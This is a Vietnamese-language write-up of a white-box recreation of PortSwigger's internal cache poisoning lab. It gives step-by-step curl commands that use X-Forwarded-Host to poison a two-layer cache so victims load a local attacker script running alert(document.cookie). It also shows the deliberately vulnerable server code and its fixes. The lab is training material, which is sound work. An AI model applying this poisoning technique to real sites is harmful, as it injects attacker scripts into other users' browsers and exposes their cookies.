# Lab: Internal cache poisoning (Bản tiếng Việt)

Bản tái hiện white-box cho lab [Internal cache poisoning](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-internal)
(PRACTITIONER) của PortSwigger Web Security Academy.

Phần thú vị nhất của lab này là có **hai** cache, và chúng key (khóa) theo hai
thứ khác nhau. Cache bên ngoài key trên toàn bộ URL, nên cache buster quen thuộc
`?cb=12345` tạo cảm giác an toàn. Không phải vậy: `geolocate.js` được lắp ráp và
lưu bởi một **internal cache** (cache nội bộ) chỉ key trên tên fragment, nên
query string không bao giờ chạm tới nó.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build
# bản lỗ hổng : http://127.0.0.1:6910
# bản vá      : http://127.0.0.1:6911
# attacker    : http://127.0.0.1:6912

# terminal khác, chứng minh toàn bộ chuỗi
py tests/verify_internal_cache_poisoning.py   # 28 passed, 0 failed -> RESULT: SOLVED
```

Muốn chạy không cần Docker (nhanh hơn khi đang sửa code):

```bash
LAB_PORT=6910 py server.py &
LAB_PORT=6911 py secure_server.py &
py exploit_server.py &
py tests/verify_internal_cache_poisoning.py
```

Toàn bộ dùng Python stdlib — không phụ thuộc bên thứ ba, vì đòn tấn công cần
kiểm soát chính xác từng byte của response header.

> Internal cache cố ý có TTL ngắn (`INTERNAL_TTL`, mặc định 6s) để thao tác
> "replay request liên tục cho tới khi fragment đổi" tái hiện được trong vài
> giây thay vì thành một cuộc đua bạn luôn thua. Bản chất lỗ hổng không phụ
> thuộc vào giá trị TTL.

---

## 2. Thử thách

Trang chủ render ba URL tuyệt đối lấy từ host của request:

```html
<link rel="canonical" href='//HOST/'/>
<script type="text/javascript" src="//HOST/resources/js/analytics.js"></script>
<script src=//HOST/js/geolocate.js?callback=loadCountry></script>
```

Site có hỗ trợ `X-Forwarded-Host`, nên request kèm header đó sẽ khiến cả ba URL
trỏ đi nơi khác. Thêm nữa, trang chủ được cache, và cache key bao gồm query
string — trông như đây chính là lớp bảo vệ.

Mục tiêu: khiến trình duyệt nạn nhân chạy `alert(document.cookie)`. Nạn nhân chỉ
ghé `/` mà thôi.

### Hai cache

| | key | nội dung |
|---|---|---|
| external (ngoài) | `path?query` | toàn bộ trang chủ đã render |
| internal (trong) | chỉ **tên** fragment | thẻ script `geolocate.js` |

`analytics.js` và canonical link được render lại mỗi request, nên chúng đổi ngay
khi bạn gửi `X-Forwarded-Host`. `geolocate.js` do một component riêng lắp ráp và
giữ trong store riêng dưới key `geolocate` — query string đơn giản không nằm
trong key đó.

Sự bất đối xứng này là dấu hiệu nhận biết: gửi `X-Forwarded-Host` kèm một cache
buster mới và quan sát **hai** trong ba URL đổi trong khi URL thứ ba giữ nguyên.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — xác nhận trang chủ là một cache oracle

```bash
curl -si 'http://127.0.0.1:6910/?cb=e1' | grep -Ei 'x-cache|cache-control'
curl -si 'http://127.0.0.1:6910/?cb=e1' | grep -Ei 'x-cache'      # hit
curl -si 'http://127.0.0.1:6910/?cb=e2' | grep -Ei 'x-cache'      # miss
```

Query string nằm trong cache key, nên `?cb=` là cache buster hiệu quả cho cache
bên ngoài.

### Bước 2 — quan sát sự bất đối xứng

```bash
curl -s 'http://127.0.0.1:6910/?cb=e2' \
     -H 'X-Forwarded-Host: 127.0.0.1:6912' \
  | grep -E 'canonical|analytics\.js|geolocate\.js'
```

```
<link rel="canonical" href='//127.0.0.1:6912/'/>
<script ... src="//127.0.0.1:6912/resources/js/analytics.js"></script>
<script src=//127.0.0.1:6910/js/geolocate.js?callback=loadCountry></script>
```

Canonical và `analytics.js` đi theo header. `geolocate.js` thì không — nó vừa
được lấy ra từ internal cache, nơi vẫn giữ giá trị dựng từ host thật. Gửi lại
request (với một cache buster **khác**, để cache ngoài tiếp tục miss) sẽ dần làm
mới fragment đó:

```bash
for i in $(seq 1 15); do
  curl -s "http://127.0.0.1:6910/?cb=r$i" -H 'X-Forwarded-Host: 127.0.0.1:6912' \
    | grep -o 'src=//[^/]*/js/geolocate'
  sleep 1
done
# ...cuối cùng in ra: src=//127.0.0.1:6912/js/geolocate
```

### Bước 3 — chứng minh internal cache bỏ qua query string

Đây là phát hiện cốt lõi. Dùng một query string **hoàn toàn mới** (để cache
ngoài miss và request thật sự tới được application) và **không** gửi
`X-Forwarded-Host`:

```bash
curl -si 'http://127.0.0.1:6910/?cb=brand-new' | grep -E 'canonical|analytics\.js|geolocate\.js'
```

```
X-Cache: miss
<link rel="canonical" href='//127.0.0.1:6910/'/>                            <-- host thật
<script ... src="//127.0.0.1:6910/resources/js/analytics.js"></script>      <-- host thật
<script src=//127.0.0.1:6912/js/geolocate.js?callback=loadCountry></script> <-- ATTACKER
```

Hai URL đã trở lại bình thường; `geolocate.js` vẫn là của attacker. Fragment bị
đầu độc độc lập với response bên ngoài.

### Bước 4 — phục vụ payload từ attacker server

`exploit_server.py` đã trả về `alert(document.cookie)` cho mọi đường dẫn
`/js/*`, đúng như những gì bạn sẽ upload lên exploit server của lab Academy:

```bash
curl -s 'http://127.0.0.1:6912/js/geolocate.js?callback=loadCountry'
# alert(document.cookie)
```

### Bước 5 — đầu độc entry bên ngoài cho `/`

Bỏ cache buster. Key bên ngoài giờ đúng bằng `/`, và response được lưu ở đó có
chứa `geolocate.js` của attacker:

```bash
curl -s -o /dev/null 'http://127.0.0.1:6910/reset'
for i in $(seq 1 15); do curl -s 'http://127.0.0.1:6910/' -H 'X-Forwarded-Host: 127.0.0.1:6912' \
  | grep -q 'src=//127.0.0.1:6912/js/geolocate' && break; sleep 1; done
```

### Bước 6 — đóng vai nạn nhân

Một `GET /` bình thường, không header tùy biến:

```bash
curl -si 'http://127.0.0.1:6910/' | grep -E 'x-cache|canonical|geolocate'
```

```
X-Cache: hit
<link rel="canonical" href='//127.0.0.1:6912/'/>
<script src=//127.0.0.1:6912/js/geolocate.js?callback=loadCountry></script>
```

Trình duyệt nạn nhân tải script từ attacker và chạy `alert(document.cookie)`.

Chuỗi tự động đầy đủ nằm trong `tests/verify_internal_cache_poisoning.py`
(28 check, chạy cho cả hai bản).

---

## 4. White-box: code lỗ hổng

`server.py` thể hiện rõ thiết kế hai lớp — hai dict, hai hàm key:

```python
EXTERNAL = {}               # url (path+query) -> (stored_at, raw bytes)
INTERNAL = {}               # fragment name   -> (stored_at, html)
EXTERNAL_TTL = 45
INTERNAL_TTL = float(os.environ.get("INTERNAL_TTL", "6"))
```

**Lỗi 1 — cache key của internal cache bỏ sót query string.**

```python
def geolocate_fragment(host):
    cached = int_get("geolocate")          # key là một chuỗi literal
    if cached is not None:
        return cached
    fragment = render_geolocate_fragment(host)
    int_put("geolocate", fragment)
    return fragment
```

Mọi request dùng chung một key `"geolocate"`, nên lần render đầu tiên thắng cho
suốt TTL. `?cb=...` — thứ bảo vệ cache ngoài — không có tác dụng gì ở đây.

**Lỗi 2 — fragment nhúng một request header không được key.**

```python
def render_geolocate_fragment(host):
    return "<script src=//%s/js/geolocate.js?callback=loadCountry></script>" % host
```

`host` chính là `X-Forwarded-Host` nếu có. Giá trị được dùng nguyên văn (không
validate), nên nó có thể trỏ tới bất kỳ origin nào. Kết hợp với Lỗi 1, host của
attacker trở thành giá trị được cache vĩnh viễn.

**Lỗi 3 — cache ngoài lưu một response phụ thuộc header không được key.**

```python
key = path_and_query
...
url_host = host if SECURE else (xfh or host)
```

Trang được lưu thay đổi theo `X-Forwarded-Host`, nhưng key không bao gồm nó và
bản lỗ hổng không gửi `Vary`. Vì vậy response có thể bị dùng lại bởi bất kỳ ai —
kể cả nạn nhân chưa từng gửi header đó.

Bản vá (`secure_server.py` → `SECURE=1`) áp ba sửa đổi, và test khẳng định từng
cái:

```python
url_host = host if SECURE else (xfh or host)          # không bao giờ tin XFH
hdrs["Vary"] = "x-forwarded-host"                     # nếu phải vary thì phải khai báo
if xfh and not re.fullmatch(r"[A-Za-z0-9.\-]+(:\d+)?", xfh):
    xfh = None                                        # loại host sai định dạng
```

cộng thêm fragment trở thành hằng số, nên không có dữ liệu người dùng nào chèn
vào được:

```python
if SECURE:
    return render_geolocate_fragment("<lab-host>")
```

---

## 5. Cách khắc phục

1. **Key mọi cache theo tất cả những gì làm thay đổi response.** Nếu trang render
   phụ thuộc `X-Forwarded-Host`, header đó phải nằm trong cache key (và trong
   `Vary`). Internal cache phải key theo host *và* mọi input khác chạm tới
   fragment.
2. **Không bao giờ dựng URL tuyệt đối từ header không tin cậy.** Lấy origin từ
   cấu hình, hoặc từ allow-list host mong đợi; validate hình dạng trước khi dùng.
3. **Không cache fragment có nhúng dữ liệu request** trừ khi key bao gồm dữ liệu
   đó. Fragment cache chỉ key theo tên chỉ an toàn với hằng số.
4. **Gửi `Vary` cho mọi thứ cache không key.** Thiếu `Vary` biến một header
   personalize vô hại thành primitive đầu độc cache.
5. **Cho cache một chẩn đoán quan sát được** (`X-Cache: hit|miss`, endpoint lộ
   cache key) để sự bất đối xứng giữa hai cache thấy được khi test, thay vì phải
   suy đoán.

---

## 6. Checklist học tập

- [ ] Vì sao `?cb=` bảo vệ cache ngoài nhưng không bảo vệ cache trong?
- [ ] Dấu hiệu nhận biết trông thế nào — bao nhiêu trong ba URL đổi, và URL nào
      đổi chậm?
- [ ] Vì sao "fragment cuối cùng sẽ được làm mới" là mắt xích quan trọng của
      exploit?
- [ ] Header duy nhất nào khiến cả ba URL do attacker kiểm soát, và vì sao nó
      không được key?
- [ ] `Vary: x-forwarded-host` thay đổi điều gì, và **không** sửa được điều gì?
- [ ] Làm sao phát hiện lớp lỗi này trên target thật chỉ với `X-Cache` và diff
      response?

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Internal cache poisoning](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-internal).*
